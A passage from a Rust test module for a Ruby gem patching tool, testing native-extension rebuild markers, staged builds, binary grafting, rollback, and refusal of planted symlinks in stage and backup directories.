        assert_eq!(
            verify_native_build(&copy.gem_dir, "pkg:gem/a@1", &record).await,
            Ok(())
        );

        // Another record, or a binary that is no longer the built one.
        let mut other = record.clone();
        other.get_mut("ext/a/a.c").unwrap().after_hash = "e".repeat(64);
        assert!(verify_native_build(&copy.gem_dir, "pkg:gem/a@1", &other)
            .await
            .is_err());
        std::fs::write(&target, b"reinstalled").unwrap();
        assert!(verify_native_build(&copy.gem_dir, "pkg:gem/a@1", &record)
            .await
            .is_err());
        std::fs::write(&target, b"rebuilt").unwrap();

        // Rollback: the added file is removed (an empty `beforeHash`), the
        // one the copy shipped is restored.
        let undo = rollback_files(&copy.gem_dir, "pkg:gem/a@1", &record).await;
        assert_eq!(undo["patches/0001.patch"].before_hash, "");
        assert_eq!(undo["ext/a/a.c"], record["ext/a/a.c"]);
        let env = RubyEnv {
            cwd: home.clone(),
            rebuild: true,
            offline: true,
            progress: None,
        };
        assert_eq!(restore_original_build(&copy.gem_dir, &env).await, Ok(true));
        assert_eq!(std::fs::read(&target).unwrap(), PREBUILT);
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let mode = std::fs::metadata(&target).unwrap().permissions().mode();
            assert_eq!(mode & 0o777, 0o755, "the binary keeps its mode");
        }
        assert!(!copy.gem_dir.join(MARKER_FILE).exists());
        assert!(!copy.gem_dir.join(BACKUP_DIR).exists());
        assert_eq!(
            rollback_files(&copy.gem_dir, "pkg:gem/a@1", &record).await,
            record
        );
        assert_eq!(restore_original_build(&copy.gem_dir, &env).await, Ok(false));
    }

    /// A marker speaks for the kind of copy it was written for, and a
    /// grafted one must name what it replaced.
    #[test]
    fn a_marker_of_the_wrong_kind_attests_nothing() {
        let tmp = tempfile::tempdir().unwrap();
        let copy = precompiled_gem(&tmp.path().join("ruby/3.4.0"));
        let after = "c".repeat(64);
        let record: HashMap<String, PatchFileInfo> =
            [("ext/a/a.c".to_string(), info(&after))].into();
        let scope = NativeScope {
            inputs: vec!["ext/a/a.c".into()],
            precompiled: Some("arm64-darwin".into()),
            ..NativeScope::default()
        };
        let grafted = BuildMarker {
            schema: GRAFT_MARKER_SCHEMA,
            sources: [("ext/a/a.c".to_string(), after.clone())].into(),
            lib_artifacts: [(
                "lib/a/3.4/a.bundle".to_string(),
                compute_git_sha256_from_bytes(PREBUILT),
            )]
            .into(),
            grafted: true,
            ..BuildMarker::default()
        };
        assert!(marker_holds(&grafted, &copy, &scope, &record));
        // Nothing replaced: nothing attested.
        let empty = BuildMarker {
            lib_artifacts: BTreeMap::new(),
            ..grafted.clone()
        };
        assert!(!marker_holds(&empty, &copy, &scope, &record));
        // A gem RubyGems builds is not attested by a graft, nor a
        // precompiled one by an extension dir's marker.
        let built = NativeScope {
            builds_extensions: true,
            precompiled: None,
            ..scope.clone()
        };
        assert!(!marker_holds(&grafted, &copy, &built, &record));
        let dir_marker = BuildMarker {
            schema: MARKER_SCHEMA,
            grafted: false,
            extension_dir: "extensions/p/3.4.0/a-1-arm64-darwin".into(),
            ..grafted.clone()
        };
        assert!(!marker_holds(&dir_marker, &copy, &scope, &record));

        // On disk: each schema is read only in its own shape.
        let write = |marker: &BuildMarker| {
            std::fs::write(
                copy.gem_dir.join(MARKER_FILE),
                serde_json::to_vec(marker).unwrap(),
            )
            .unwrap();
            read_marker_sync(&copy.gem_dir)
        };
        assert_eq!(write(&grafted), Some(grafted.clone()));
        assert_eq!(write(&dir_marker), Some(dir_marker.clone()));
        for (schema, is_graft) in [
            (MARKER_SCHEMA, true),
            (GRAFT_MARKER_SCHEMA, false),
            (3, true),
        ] {
            let odd = BuildMarker {
                schema,
                grafted: is_graft,
                ..grafted.clone()
            };
            assert_eq!(write(&odd), None, "schema {schema}, grafted {is_graft}");
        }
        // The marker a release before the graft wrote still reads.
        std::fs::write(
            copy.gem_dir.join(MARKER_FILE),
            "{\"schema\":1,\"sources\":{},\"extensionDir\":\"extensions/p/3.4.0/a-1\",\
             \"extArtifacts\":{},\"libArtifacts\":{}}",
        )
        .unwrap();
        assert!(read_marker_sync(&copy.gem_dir).is_some_and(|m| !m.grafted));
    }

    // ── a build staged from the source gem ──────────────────────────────

    /// A staged build takes the place of the installed extension dir and
    /// its `lib/` copies, with the original backed up and the marker
    /// written, as an in-place rebuild leaves them; rollback restores it.
    #[tokio::test]
    async fn a_staged_build_replaces_the_installed_one() {
        let tmp = tempfile::tempdir().unwrap();
        let home = tmp.path().join("home");
        let copy = installed_gem(&home, "lib");
        let ext = home.join("extensions/p/3.4.0/a-1");
        std::fs::create_dir_all(ext.join("a")).unwrap();
        std::fs::write(ext.join("a/a.so"), b"original").unwrap();
        std::fs::write(ext.join(BUILD_COMPLETE), b"").unwrap();
        std::fs::create_dir_all(copy.gem_dir.join("lib/a")).unwrap();
        std::fs::write(copy.gem_dir.join("lib/a/a.so"), b"original").unwrap();
        let probe = Probe {
            ruby: PathBuf::from("/r"),
            gem_dir: copy.gem_dir.clone(),
            extension_dir: ext.clone(),
            require_path: "lib".to_string(),
            require_paths: vec!["lib".to_string()],
            lib_dir: copy.gem_dir.join("lib"),
            facts: None,
        };
        let stage = open_stage(&copy).unwrap();
        assert!(stage.home.starts_with(&home), "staged inside the gem home");
        let label = "extensions/p/3.4.0/a-1".to_string();
        let staged_ext = stage.home.join(&label);
        let staged_gem = stage.home.join("gems/a-1");
        std::fs::create_dir_all(staged_ext.join("a")).unwrap();
        std::fs::create_dir_all(staged_gem.join("lib/a")).unwrap();
        std::fs::write(staged_ext.join("a/a.so"), b"rebuilt").unwrap();
        std::fs::write(staged_ext.join(BUILD_COMPLETE), b"").unwrap();
        std::fs::write(staged_gem.join("lib/a/a.so"), b"rebuilt").unwrap();
        let built = StagedBuild {
            gem: StagedGem {
                gem_dir: staged_gem,
                spec_path: stage.home.join("specifications/a-1.gemspec"),
            },
            extension_dir: staged_ext,
            label,
        };
        let after = "c".repeat(64);
        let record: HashMap<String, PatchFileInfo> =
            [("ext/a/a.c".to_string(), info(&after))].into();
        let scope = NativeScope {
            inputs: vec!["ext/a/a.c".into()],
            builds_extensions: true,
            ..NativeScope::default()
        };

        // A build for another ABI is not this copy's.
        let foreign = StagedBuild {
            label: "extensions/p/3.3.0/a-1".to_string(),
            ..built.clone()
        };
        let why = install_staged_build(&copy, &probe, &scope, &record, &foreign, Some(&[]));
        assert!(why.unwrap_err().contains("not the installed extension's"));
        assert_eq!(std::fs::read(ext.join("a/a.so")).unwrap(), b"original");
        assert!(!copy.gem_dir.join(BACKUP_DIR).exists());

        install_staged_build(&copy, &probe, &scope, &record, &built, Some(&[])).unwrap();
        assert_eq!(std::fs::read(ext.join("a/a.so")).unwrap(), b"rebuilt");
        assert!(ext.join(BUILD_COMPLETE).is_file());
        assert_eq!(
            std::fs::read(copy.gem_dir.join("lib/a/a.so")).unwrap(),
            b"rebuilt"
        );
        assert!(!parked_build_path(&ext).exists());
        let marker = read_marker_sync(&copy.gem_dir).unwrap();
        assert_eq!(marker.schema, MARKER_SCHEMA);
        assert!(marker_holds(&marker, &copy, &scope, &record));
        close_stage(stage, &copy).await;
        assert!(!home.join(BUILD_STAGE_DIR).exists(), "the stage is gone");

        let env = RubyEnv {
            cwd: home.clone(),
            rebuild: true,
            offline: true,
            progress: None,
        };
        assert_eq!(restore_original_build(&copy.gem_dir, &env).await, Ok(true));
        assert_eq!(std::fs::read(ext.join("a/a.so")).unwrap(), b"original");
        assert_eq!(
            std::fs::read(copy.gem_dir.join("lib/a/a.so")).unwrap(),
            b"original"
        );
    }

    /// A stage an interrupted run left is only disk space: the next run of
    /// the copy drops it. One a live run holds is left to that run.
    #[cfg(unix)]
    #[test]
    fn a_stale_stage_is_swept_and_a_live_one_is_not() {
        let tmp = tempfile::tempdir().unwrap();
        let home = tmp.path().join("home");
        let copy = installed_gem(&home, "lib");
        let root = stage_root(&copy);
        std::fs::create_dir_all(root.join("home/gems/a-1")).unwrap();
        std::fs::write(root.join("home/gems/a-1/half"), b"x").unwrap();

        // Left behind: recovery (the start of `apply` and `rollback`)
        // removes it and the dir that held it.
        assert!(!recover_interrupted_rebuild_sync(&copy, Some("lib")).unwrap());
        assert!(!home.join(BUILD_STAGE_DIR).exists());

        // Held by a run that is still building.
        let stage = open_stage(&copy).unwrap();
        let refused = sweep_stale_stage(&copy).unwrap_err();
        assert_eq!(refused.kind(), std::io::ErrorKind::WouldBlock);
        let busy = open_stage(&copy).err().unwrap();
        assert!(matches!(busy, StageFailure::Busy(_)), "{busy:?}");
        let why = busy.describe();
        assert!(why.contains("right now"), "{why}");
        assert!(stage.home.is_dir());
        drop(stage);
        // The holder gone: a sibling test forking right now keeps a copy
        // of the descriptor, and the lock with it, until it execs.
        loop {
            match sweep_stale_stage(&copy) {
                Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => {
                    std::thread::sleep(Duration::from_millis(10));
                }
                swept => break swept.unwrap(),
            }
        }
        assert!(!root.exists());

        // A link planted where the stage goes is not written through.
        let elsewhere = tmp.path().join("elsewhere");
        std::fs::create_dir_all(&elsewhere).unwrap();
        std::os::unix::fs::symlink(&elsewhere, home.join(BUILD_STAGE_DIR)).unwrap();
        let why = open_stage(&copy).err().unwrap().describe();
        assert!(why.contains("is not a directory"), "{why}");
        assert_eq!(std::fs::read_dir(&elsewhere).unwrap().count(), 0);
    }

    /// A stand-in `ruby` for a precompiled copy's probe: it builds
    /// extensions into `<home>/extensions/<platform dir>/<abi>` and says
    /// `runs` when asked whether it runs the gem's platform.
    #[cfg(unix)]
    fn fake_platform_ruby(dir: &Path, platform_dir: &str, abi: &str, runs: &str) -> PathBuf {
        use std::os::unix::fs::PermissionsExt;
        std::fs::create_dir_all(dir).unwrap();
        let ruby = dir.join("ruby");
        std::fs::write(
            &ruby,
            format!(
                "#!/bin/sh\nprintf '%s\\n' \"$3 $4 $5\" >> '{}'\n\
                 printf 'sp_extensions_dir\\t%s\\n' \"$4/extensions/{platform_dir}/{abi}\"\n\
                 printf 'sp_ruby\\t3.4.10\\t3.6.9\\tbundle\\t{platform_dir}\\t{runs}\\n'\n",
                dir.join("calls").display()
            ),
        )
        .unwrap();
        std::fs::set_permissions(&ruby, std::fs::Permissions::from_mode(0o755)).unwrap();
        ruby
    }

    /// [`find_ruby`] for a precompiled copy, over a script written a moment ago
    /// ([`find_fresh_ruby`] says why it is tried again).
    #[cfg(unix)]
    async fn find_fresh_platform_ruby(
        copy: &GemCopy,
        env: &RubyEnv,
        preflight: &Preflight,
    ) -> Result<Probe, String> {
        loop {
            match find_ruby(copy, env, preflight.clone(), Some("arm64-darwin")).await {
                Err(why) if why.contains("os error 26") => {
                    tokio::time::sleep(Duration::from_millis(20)).await;
                }
                found => return found,
            }
        }
    }

    /// A precompiled copy has no extension dir to match a Ruby to. Its
    /// owner runs the gem's platform and builds for the ABI the home's
    /// other native gems were built for, or, in a home with none, the ABI
    /// the home's dir name carries.
    #[cfg(unix)]
    #[tokio::test]
    async fn a_precompiled_copys_ruby_is_matched_by_platform_and_abi() {
        let tmp = tempfile::tempdir().unwrap();
        let home = tmp.path().join("vendor/bundle/ruby/3.4.0");
        let copy = precompiled_gem(&home);
        let env = RubyEnv {
            cwd: tmp.path().to_path_buf(),
            rebuild: true,
            offline: true,
            progress: None,
        };
        let bin = tmp.path().join("bin");
        let preflight = |candidates: Vec<PathBuf>| {
            let installed = extension_dir_slots(&copy)
                .iter()
                .filter_map(|slot| slot.parent().map(Path::to_path_buf))
                .collect();
            Preflight {
                installed,
                candidates,
                require_paths: vec!["lib".to_string()],
            }
        };

        // No extension dirs in the home: its dir name carries the ABI.
        let ruby = fake_platform_ruby(&bin.join("a"), "arm64-darwin-25", "3.4.0", "yes");
        let probe = find_fresh_platform_ruby(&copy, &env, &preflight(vec![ruby.clone()]))
            .await
            .unwrap();
        assert_eq!(probe.ruby, ruby);
        assert_eq!(probe.lib_dir, copy.gem_dir.join("lib"));
        assert_eq!(
            probe.facts.as_ref().and_then(RubyFacts::minor).as_deref(),
            Some("3.4")
        );
        assert_eq!(
            std::fs::read_to_string(bin.join("a/calls")).unwrap(),
            format!("extensions_dir {} arm64-darwin\n", home.display()),
            "the probe names the gem home and the gem's platform, nothing of the gem"
        );
        let other_abi = fake_platform_ruby(&bin.join("b"), "arm64-darwin-25", "3.3.0", "yes");
        let why = find_fresh_platform_ruby(&copy, &env, &preflight(vec![other_abi.clone()]))
            .await
            .unwrap_err();
        assert!(why.contains("another Ruby ABI"), "{why}");
        // The first candidate that owns the home is the one.
        let both = preflight(vec![other_abi, ruby.clone()]);
        let probe = find_fresh_platform_ruby(&copy, &env, &both).await.unwrap();
        assert_eq!(probe.ruby, ruby);

        // A Ruby that does not run the gem's platform.
        let foreign = fake_platform_ruby(&bin.join("c"), "x86_64-linux", "3.4.0", "no");
        let why = find_fresh_platform_ruby(&copy, &env, &preflight(vec![foreign]))
            .await
            .unwrap_err();
        assert!(why.contains("does not run arm64-darwin gems"), "{why}");

        // The home's other native gems were built for 3.4.0, under an OS
        // release's platform dir this Ruby no longer spells the same way.
        std::fs::create_dir_all(home.join("extensions/arm64-darwin-24/3.4.0/racc-1.8.1")).unwrap();
        let probe = find_fresh_platform_ruby(&copy, &env, &preflight(vec![ruby.clone()]))
            .await
            .unwrap();
        assert_eq!(probe.ruby, ruby);
        let static_ruby =
            fake_platform_ruby(&bin.join("d"), "arm64-darwin-25", "3.4.0-static", "yes");
        let why = find_fresh_platform_ruby(&copy, &env, &preflight(vec![static_ruby]))
            .await
            .unwrap_err();
        assert!(why.contains("another Ruby ABI"), "{why}");
    }

    /// A release variant is matched to an installed copy by a file it
    /// replaces. A build input of the ruby-platform record that a native
    /// copy does not hold is not such a file: the copy was built (or
    /// shipped prebuilt), it is not another gem. Records and copies nothing
    /// here rebuilds from the source gem keep every file.
    #[tokio::test]
    async fn absent_build_inputs_do_not_decide_the_installed_variant() {
        let tmp = tempfile::tempdir().unwrap();
        let copy = precompiled_gem(&tmp.path().join("home"));
        let record: HashMap<String, PatchFileInfo> = [
            ("ext/a/a.c".to_string(), info(&"c".repeat(64))),
            ("patches/0001.patch".to_string(), info(&"d".repeat(64))),
            ("lib/a/gone.rb".to_string(), info(&"e".repeat(64))),
        ]
        .into();
        let keys = |files: &HashMap<String, PatchFileInfo>| {
            let mut keys: Vec<String> = files.keys().cloned().collect();
            keys.sort();
            keys
        };
        // The source gem's record, qualified or not: the input the copy
        // never shipped is left out; a missing Ruby file still tells.
        for purl in ["pkg:gem/a@1", "pkg:gem/a@1?platform=ruby"] {
            let telling = discriminating_files(&copy.gem_dir, purl, &record).await;
            assert_eq!(keys(&telling), ["ext/a/a.c", "lib/a/gone.rb"], "{purl}");
        }
        // Another platform's record, and another ecosystem's.
        for purl in [
            "pkg:gem/a@1?platform=java",
            "pkg:gem/a@1?platform=arm64-darwin",
            "pkg:pypi/a@1",
        ] {
            let telling = discriminating_files(&copy.gem_dir, purl, &record).await;
            assert_eq!(keys(&telling), keys(&record), "{purl}");
        }

        // A gem RubyGems built, whose build removed an input.
        let built = installed_gem(&tmp.path().join("built"), "lib");
        let removed: HashMap<String, PatchFileInfo> =
            [("ports/value.txt".to_string(), info(&"c".repeat(64)))].into();
        let telling = discriminating_files(&built.gem_dir, "pkg:gem/a@1", &removed).await;
        assert!(telling.is_empty(), "{:?}", keys(&telling));

        // The JRuby build is another archive of the same release: a C
        // build input of the ruby record it does not ship says nothing
        // about it. A file it ships tells, and so does a Ruby file it
        // lacks (`a_jvm_copy_is_judged_by_the_files_it_takes`).
        let java = jvm_gem(&tmp.path().join("java"));
        let telling = discriminating_files(&java.gem_dir, "pkg:gem/a@1", &record).await;
        assert_eq!(keys(&telling), ["ext/a/a.c", "lib/a/gone.rb"]);
    }

    /// A gem tree can come from the repository being scanned, so nothing in
    /// it may steer a delete: a link planted where the stage dir goes (to
    /// the home's own `gems/`, or to a dir outside it) is neither swept
    /// through nor staged into. The dir named `<gem>-<version>` behind the
    /// link stays.
    #[cfg(unix)]
    #[test]
    fn a_planted_stage_link_steers_no_delete() {
        let tmp = tempfile::tempdir().unwrap();
        let outside = tmp.path().join("outside");
        std::fs::create_dir_all(outside.join("a-1")).unwrap();
        std::fs::write(outside.join("a-1/keep"), b"x").unwrap();
        for (case, target) in [
            ("the home's gems dir", PathBuf::from("gems")),
            ("a dir outside the home", outside.clone()),
        ] {
            let home = tmp.path().join(case.replace([' ', '\''], "_"));
            let copy = installed_gem(&home, "lib");
            std::fs::write(copy.gem_dir.join("lib/a.rb"), b"x").unwrap();
            std::os::unix::fs::symlink(&target, home.join(BUILD_STAGE_DIR)).unwrap();

            // The start of every native apply, gem rollback and refresh.
            assert!(
                !recover_interrupted_rebuild_sync(&copy, Some("lib")).unwrap(),
                "{case}"
            );
            sweep_stale_stage(&copy).unwrap();
            assert!(
                copy.gem_dir.join("lib/a.rb").is_file(),
                "{case}: the gem was deleted"
            );
            assert!(outside.join("a-1/keep").is_file(), "{case}");
            assert!(
                crate::utils::containment::is_link(&home.join(BUILD_STAGE_DIR)),
                "{case}: the link is left"
            );
            let why = open_stage(&copy).err().unwrap().describe();
            assert!(why.contains("is not a directory"), "{case}: {why}");
            assert!(copy.gem_dir.join("lib/a.rb").is_file(), "{case}");
            assert!(outside.join("a-1/keep").is_file(), "{case}");
        }

        // The stage dir itself as a link, under a real stage root.
        let home = tmp.path().join("leaf");
        let copy = installed_gem(&home, "lib");
        std::fs::create_dir_all(home.join(BUILD_STAGE_DIR)).unwrap();
        std::os::unix::fs::symlink(outside.join("a-1"), stage_root(&copy)).unwrap();
        sweep_stale_stage(&copy).unwrap();
        assert!(outside.join("a-1/keep").is_file());
        assert!(open_stage(&copy).is_err());
        assert!(outside.join("a-1/keep").is_file());
    }

    /// Only "not found" says a path holds nothing. One that cannot be
    /// probed (a parent that is a file; a directory that may not be
    /// searched) may hold a planted link, so it is refused like one: the
    /// stage is neither swept nor opened, a backup is not restored through,
    /// and a file the own-source proof cannot look at proves nothing. Each
    /// refusal names the path.
    #[cfg(unix)]
    #[tokio::test]
    async fn an_unprobeable_path_is_never_taken_for_a_real_one() {
        use std::os::unix::fs::PermissionsExt;
        let tmp = tempfile::tempdir().unwrap();
        let home = tmp.path().join("home");
        let copy = installed_gem(&home, "lib");
        std::fs::write(copy.gem_dir.join("lib/a.rb"), b"x").unwrap();

        let link = tmp.path().join("link");
        std::os::unix::fs::symlink(&home, &link).unwrap();
        let why = refuse_link(&link, "an extension dir").unwrap_err();
        assert!(
            why.to_string()
                .contains("is a symlink, not an extension dir"),
            "{why}"
        );
        refuse_link(&tmp.path().join("missing"), "a dir").unwrap();
        refuse_link(&home, "a dir").unwrap();
        // ENOTDIR: a file where a directory is named.
        let through_file = copy.gem_dir.join("lib/a.rb/below");
        let why = refuse_link(&through_file, "a dir").unwrap_err().to_string();
        assert!(
            why.contains("lib/a.rb/below") && why.contains("could not be checked"),
            "{why}"
        );

        // Root searches any directory: the rest needs a user.
        if unsafe { libc::geteuid() } == 0 {
            eprintln!("skipping the unreadable-directory cases: running as root");
            return;
        }
        let mode = |path: &Path, mode: u32| {
            std::fs::set_permissions(path, std::fs::Permissions::from_mode(mode)).unwrap()
        };

        // A stage a dead run left, in a gem home that may not be searched.
        let root = stage_root(&copy);
        std::fs::create_dir_all(root.join("home")).unwrap();
        std::fs::write(root.join("home/half"), b"x").unwrap();
        mode(&home, 0o000);
        let named = stage_dirs(&copy);
        let swept = sweep_stale_stage(&copy);
        let opened = open_stage(&copy).map(|_| ()).map_err(|e| e.describe());
        mode(&home, 0o755);
        for why in [named.unwrap_err(), opened.unwrap_err()] {
            assert!(
                why.contains(BUILD_STAGE_DIR)
                    && why.contains("could not be checked")
                    && why.contains("ermission denied"),
                "{why}"
            );
        }
        swept.unwrap();
        assert!(
            root.join("home/half").is_file(),
            "an unverified stage was swept"
        );

        // A file the installed copy holds, where it cannot be looked at: the
        // archive's differs, and the proof must not pass on the rest.
        let (installed, staged) = (tmp.path().join("installed"), tmp.path().join("staged"));
        for (tree, lib) in [(&installed, "theirs"), (&staged, "ours")] {
            std::fs::create_dir_all(tree.join("lib")).unwrap();
            std::fs::create_dir_all(tree.join("ext/a")).unwrap();
            std::fs::write(tree.join("lib/a.rb"), lib).unwrap();
            std::fs::write(tree.join("ext/a/a.c"), b"int a;").unwrap();
        }
        mode(&installed.join("lib"), 0o000);
        let proved = prove_own_source(&installed, &staged, &HashMap::new());
        mode(&installed.join("lib"), 0o755);
        let why = proved.unwrap_err();
        assert!(
            why.contains("lib/a.rb") && why.contains("could not be checked"),
            "{why}"
        );
        let why = prove_own_source(&installed, &staged, &HashMap::new()).unwrap_err();
        assert!(why.contains("lib/a.rb differs"), "{why}");

        // A gem dir that may not be searched: whether it holds a backup (or
        // a link planted where one goes) cannot be told, so rollback does
        // not report the copy as carrying none.
        let env = RubyEnv {
            cwd: tmp.path().to_path_buf(),
            rebuild: true,
            offline: true,
            progress: None,
        };
        mode(&copy.gem_dir, 0o000);
        let restored = restore_original_build(&copy.gem_dir, &env).await;
        mode(&copy.gem_dir, 0o755);
        let why = restored.unwrap_err();
        assert!(
            why.contains(BACKUP_DIR)
                && why.contains("could not be checked")
                && why.contains("gem pristine a"),
            "{why}"
        );
        assert_eq!(restore_original_build(&copy.gem_dir, &env).await, Ok(false));

        // A backup dir that may not be searched: its description cannot be
        // probed, so the backup is not taken for missing (which would have
        // rollback rebuild in place over it, or report nothing to restore).
        let backup = copy.gem_dir.join(BACKUP_DIR);
        std::fs::create_dir_all(&backup).unwrap();
        std::fs::write(backup.join(BACKUP_INFO), b"{}").unwrap();
        mode(&backup, 0o000);
        let restored = restore_original_build(&copy.gem_dir, &env).await;
        mode(&backup, 0o755);
        let why = restored.unwrap_err();
        assert!(
            why.contains(BACKUP_INFO)
                && why.contains("could not be checked")
                && why.contains("gem pristine a"),
            "{why}"
        );
        assert!(backup.join(BACKUP_INFO).is_file());
    }

    /// A marker that is there and cannot be read is not "no marker": a
    /// rollback with no backup to restore does not report such a copy as
    /// carrying nothing. With no marker file at all, it does.
    #[tokio::test]
    async fn a_marker_that_cannot_be_read_is_not_taken_for_none() {
        let tmp = tempfile::tempdir().unwrap();
        let copy = installed_gem(&tmp.path().join("home"), "lib");
        let env = RubyEnv {
            cwd: tmp.path().to_path_buf(),
            rebuild: true,
            offline: true,
            progress: None,
        };
        assert_eq!(read_marker_strict(&copy.gem_dir).unwrap(), None);
        assert_eq!(restore_original_build(&copy.gem_dir, &env).await, Ok(false));

        let marker = copy.gem_dir.join(MARKER_FILE);
        for unreadable in [
            "not json".to_string(),
            // A schema this version does not know.
            serde_json::json!({ "schema": 99, "sources": {} }).to_string(),
        ] {
            std::fs::write(&marker, &unreadable).unwrap();
            assert_eq!(read_marker_sync(&copy.gem_dir), None);
            let why = restore_original_build(&copy.gem_dir, &env)
                .await
                .unwrap_err();
            assert!(
                why.contains(MARKER_FILE)
                    && why.contains("could not be read as a build marker")
                    && why.contains("gem pristine a"),
                "{unreadable}: {why}"
            );
            assert!(marker.is_file(), "the marker is left");
        }
    }

    /// Where a directory cannot be locked, nothing vouches that a stage is
    /// dead: one whose heartbeat is younger than any live step lasts is
    /// left to the run that may still be building in it, and the purl is
    /// refused until it is older.
    #[test]
    fn an_unlockable_stage_is_swept_only_when_provably_dead() {
        let tmp = tempfile::tempdir().unwrap();
        let home = tmp.path().join("home");
        let copy = installed_gem(&home, "lib");
        let root = stage_root(&copy);
        std::fs::create_dir_all(root.join("home/gems/a-1")).unwrap();
        std::fs::write(root.join("home/gems/a-1/half"), b"x").unwrap();
        std::fs::write(root.join(STAGE_HEARTBEAT), b"").unwrap();
        let unlockable = |_: &Path| -> std::io::Result<Option<std::fs::File>> { Ok(None) };

        let refused = sweep_stale_stage_with(&copy, unlockable).unwrap_err();
        assert_eq!(refused.kind(), std::io::ErrorKind::WouldBlock);
        assert!(
            root.join("home/gems/a-1/half").is_file(),
            "a live stage was swept"
        );
        let why = recovery_refusal(&copy, &refused);
        assert!(why.contains("cannot be locked here"), "{why}");

        // The heartbeat and the dir both older than any step of a build.
        let long_ago = std::time::SystemTime::now() - UNLOCKED_STAGE_AGE - Duration::from_secs(60);
        for path in [root.join(STAGE_HEARTBEAT), root.clone()] {
            let times = std::fs::FileTimes::new().set_modified(long_ago);
            // A directory opens for this on Unix; elsewhere the heartbeat
            // file alone is aged, and the dir's own time still holds it.
            if let Ok(file) = std::fs::File::open(&path) {
                let _ = file.set_times(times);
            }
        }
        #[cfg(unix)]
        assert!(unlocked_stage_is_dead(&root), "an aged stage is dead");
        if unlocked_stage_is_dead(&root) {
            sweep_stale_stage_with(&copy, unlockable).unwrap();
            assert!(!root.exists(), "a dead stage is swept");
            assert!(!home.join(BUILD_STAGE_DIR).exists());
        }
        // A stage with no heartbeat at all is judged by its dir alone.
        std::fs::create_dir_all(&root).unwrap();
        assert!(!unlocked_stage_is_dead(&root));
    }

    /// A grafted copy is held to what a normal install is: the build is
    /// for the Ruby that made it. It is attested as soon as its marker
    /// holds, in a gem home that names no Ruby too, whatever binaries the
    /// gem ships for other Rubies. A second Ruby's `apply` adds its binary
    /// to the same marker and backup; a grafted binary that no longer
    /// hashes as built attests nothing; rollback restores every one.
    #[tokio::test]
    async fn a_grafted_copy_is_attested_from_its_first_graft() {
        let tmp = tempfile::tempdir().unwrap();
        // No ABI in its name, no compiled gem in it: any Ruby's home.
        let home = tmp.path().join("gems-home");
        let copy = precompiled_gem(&home);
        assert_eq!(home_minor(&copy), None);
        let (for_33, for_34) = (
            copy.gem_dir.join("lib/a/3.3/a.bundle"),
            copy.gem_dir.join("lib/a/3.4/a.bundle"),
        );
        let record: HashMap<String, PatchFileInfo> = [(
            "ext/a/a.c".to_string(),
            PatchFileInfo {
                before_hash: compute_git_sha256_from_bytes(b"int a;"),
                after_hash: "c".repeat(64),
                mode: None,
            },
        )]
        .into();
        let scope = InstalledGem::at(&copy.gem_dir)
            .await
            .scope("pkg:gem/a@1", &record);
        assert_eq!(built_state(&copy, &scope, &record), Built::No);

        // Ruby 3.4 runs `apply`: attested from here on.
        let staged = staged_build(
            &tmp.path().join("stage34"),
            &["a/a.bundle"],
            b"built by 3.4",
        );
        let grafts = plan_graft(&copy, &probe_for(&copy, "3.4.10"), &staged).unwrap();
        assert!(back_up_prebuilt(&copy, &grafts, &[]).unwrap());
        graft_binaries(&copy, &scope, &record, &grafts).unwrap();
        assert_eq!(std::fs::read(&for_33).unwrap(), PREBUILT);
        assert_eq!(
            verify_native_build(&copy.gem_dir, "pkg:gem/a@1", &record).await,
            Ok(())
        );
        // Another Ruby may be the one running `apply` next: it is asked.
        assert_eq!(
            built_state(&copy, &scope, &record),
            Built::ForRubies(vec!["3.4".to_string()])
        );

        // Ruby 3.3 runs `apply`: its binary joins the marker and the backup.
        let staged = staged_build(
            &tmp.path().join("stage33"),
            &["a/a.bundle"],
            b"built by 3.3",
        );
        let grafts = plan_graft(&copy, &probe_for(&copy, "3.3.6"), &staged).unwrap();
        assert!(!back_up_prebuilt(&copy, &grafts, &[]).unwrap());
        graft_binaries(&copy, &scope, &record, &grafts).unwrap();
        assert_eq!(std::fs::read(&for_33).unwrap(), b"built by 3.3");
        assert_eq!(std::fs::read(&for_34).unwrap(), b"built by 3.4");
        let marker = read_marker_sync(&copy.gem_dir).unwrap();
        assert_eq!(
            marker.lib_artifacts.keys().collect::<Vec<_>>(),
            ["lib/a/3.3/a.bundle", "lib/a/3.4/a.bundle"]
        );
        assert_eq!(
            verify_native_build(&copy.gem_dir, "pkg:gem/a@1", &record).await,
            Ok(())
        );
        // Every binary the gem ships is grafted: no Ruby is left to ask.
        assert_eq!(built_state(&copy, &scope, &record), Built::Yes);

        // A grafted binary that is no longer the built one (the gem was
        // reinstalled over it): the marker attests nothing.
        std::fs::write(&for_33, PREBUILT).unwrap();
        assert_eq!(
            verify_native_build(&copy.gem_dir, "pkg:gem/a@1", &record).await,
            Err(NOT_REBUILT_REASON.to_string())
        );
        assert_eq!(built_state(&copy, &scope, &record), Built::No);
        std::fs::write(&for_33, b"built by 3.3").unwrap();

        let env = RubyEnv {
            cwd: home.clone(),
            rebuild: true,
            offline: true,
            progress: None,
        };
        assert_eq!(restore_original_build(&copy.gem_dir, &env).await, Ok(true));
        for binary in [&for_33, &for_34] {
            assert_eq!(
                std::fs::read(binary).unwrap(),
                PREBUILT,
                "{}",
                binary.display()
            );
        }
    }

    /// The record of the platform gem `a-1-arm64-darwin` itself: its C
    /// source and the binary of each Ruby minor, with the blobs of the
    /// patched and the original content under `blobs`. `(record, patched)`: `patched` is
    /// the content each file holds after the patch.
    fn own_build_record(
        blobs: &Path,
    ) -> (HashMap<String, PatchFileInfo>, Vec<(&'static str, Vec<u8>)>) {
        std::fs::create_dir_all(blobs).unwrap();
        let patched: Vec<(&'static str, &[u8], Vec<u8>)> = vec![
            ("ext/a/a.c", b"int a;", b"int a = 1;".to_vec()),
            ("lib/a/3.3/a.bundle", PREBUILT, b"the patch's 3.3".to_vec()),
            ("lib/a/3.4/a.bundle", PREBUILT, b"the patch's 3.4".to_vec()),
        ];
        let mut record = HashMap::new();
        for (file, before, after) in &patched {
            let entry = PatchFileInfo {
                before_hash: compute_git_sha256_from_bytes(before),
                after_hash: compute_git_sha256_from_bytes(after),
                mode: None,
            };
            std::fs::write(blobs.join(&entry.after_hash), after).unwrap();
            // What `rollback` restores.
            std::fs::write(blobs.join(&entry.before_hash), before).unwrap();
            record.insert(file.to_string(), entry);
        }
        let patched = patched.into_iter().map(|(file, _, after)| (file, after));
        (record, patched.collect())
    }

    const OWN_PURL: &str = "pkg:gem/a@1?platform=arm64-darwin";

    /// `apply` of `record` under `purl` on `copy`, with a rebuild allowed
